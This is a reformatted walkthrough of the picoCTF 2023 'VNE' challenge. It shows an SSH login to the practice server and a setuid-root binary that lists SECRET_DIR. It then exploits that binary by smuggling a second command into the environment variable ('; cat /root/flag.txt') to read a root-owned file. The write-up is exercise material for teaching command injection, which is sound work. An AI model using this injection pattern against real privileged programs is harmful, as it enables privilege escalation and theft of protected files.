# VNE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88198F15EF3A04D8`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2023/Binary_Exploitation/VNE.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Binary_Exploitation/VNE.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/387

## Concept

Challenge link: https://learn.cylabacademy.org/library/387

## Objective

Reproduce the documented solution for VNE and recover the flag.

## Prerequisites

- We can list any directory of our choice as root. The program probable does something like ls $SECRET_DIR. Let's try to verify this Great, now we can inject additional commands in the variable to get the flag as suggested in the hints.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Connect to the server
- Set the environment variable
- Set the environment variable (command 2)

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/387

**Expected:** Level: Medium
Points: 200
Tags: picoCTF 2023, Binary Exploitation, bash, env, injection
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: JUNIAS BONOU

Description:
We've got a binary that can list directories as root, try it out !!

ssh to saturn.picoctf.net:61680, and run the binary named "bin" once connected. 
Login as ctf-player with the password, d8819d45
 
Hints:
1. Have you checked the content of the /root folder
2. Find a way to add more instructions to the ls

### analysis: Connect to the server

We start by connecting to the server And then we look for the bin binary mentioned in the challenge description Note that the bin binary has the setuid bit set! Ok, let's set the SECRET_DIR environment variable to /root as suggested in the hints.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2023/Binary_Exploitation/VNE]
└─$ ssh -p 61680 ctf-player@saturn.picoctf.net
The authenticity of host '[saturn.picoctf.net]:61680 ([{target_ip}]:61680)' can't be established.
ED25519 key fingerprint is SHA256:HPhB80jvwzwsykN/XSDUt9zGDYpkIHHd9PMoDlkzWpw.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[saturn.picoctf.net]:61680' (ED25519) to the list of known hosts.
ctf-player@saturn.picoctf.net's password:
<REDACTED_SECRET> to Ubuntu 20.04.3 LTS (GNU/Linux 5.19.0-1024-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

ctf-player@pico-chall$
```

**Expected:** ctf-player@pico-chall$ ls -la
total 24
drwxr-xr-x 1 ctf-player ctf-player    20 Nov  5 08:46 .
drwxr-xr-x 1 root       root          24 Aug  4 22:04 ..
drwx------ 2 ctf-player ctf-player    34 Nov  5 08:46 .cache
-rw-r--r-- 1 root       root          67 Aug  4 22:05 .profile
-rwsr-xr-x 1 root       root       18752 Aug  4 22:05 bin
ctf-player@pico-chall$ ./bin
Error: SECRET_DIR environment variable is not set
ctf-player@pico-chall$

### analysis: Set the environment variable

We can list any directory of our choice as root. The program probable does something like ls $SECRET_DIR. Let's try to verify this Great, now we can inject additional commands in the variable to get the flag as suggested in the hints.

```bash
ctf-player@pico-chall$ SECRET_DIR=/root
ctf-player@pico-chall$ ./bin
Error: SECRET_DIR environment variable is not set
ctf-player@pico-chall$ export SECRET_DIR
ctf-player@pico-chall$ ./bin
Listing the content of /root as root:
flag.txt
```

### analysis: Set the environment variable (command 2)

We can list any directory of our choice as root. The program probable does something like ls $SECRET_DIR. Let's try to verify this Great, now we can inject additional commands in the variable to get the flag as suggested in the hints.

```bash
ctf-player@pico-chall$ SECRET_DIR="-l /root/flag.txt"
ctf-player@pico-chall$ ./bin
Listing the content of -l /root/flag.txt as root:
-rw------- 1 root root 41 Aug  4 22:05 /root/flag.txt
```

### flag_recovery: Get the flag

Finally, we append a cat command and an echo command to read the output more easily And there we have the flag. For additional information, please see the references below.

```bash
ctf-player@pico-chall$ SECRET_DIR="-l /root/flag.txt; cat /root/flag.txt; echo"
ctf-player@pico-chall$ ./bin
Listing the content of -l /root/flag.txt; cat /root/flag.txt; echo as root:
-rw------- 1 root root 41 Aug  4 22:05 /root/flag.txt
<REDACTED_FLAG>
ctf-player@pico-chall$
```

**Expected:** output more easily And there we have the flag.

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2023/Binary_Exploitation/VNE.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Binary_Exploitation/VNE.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
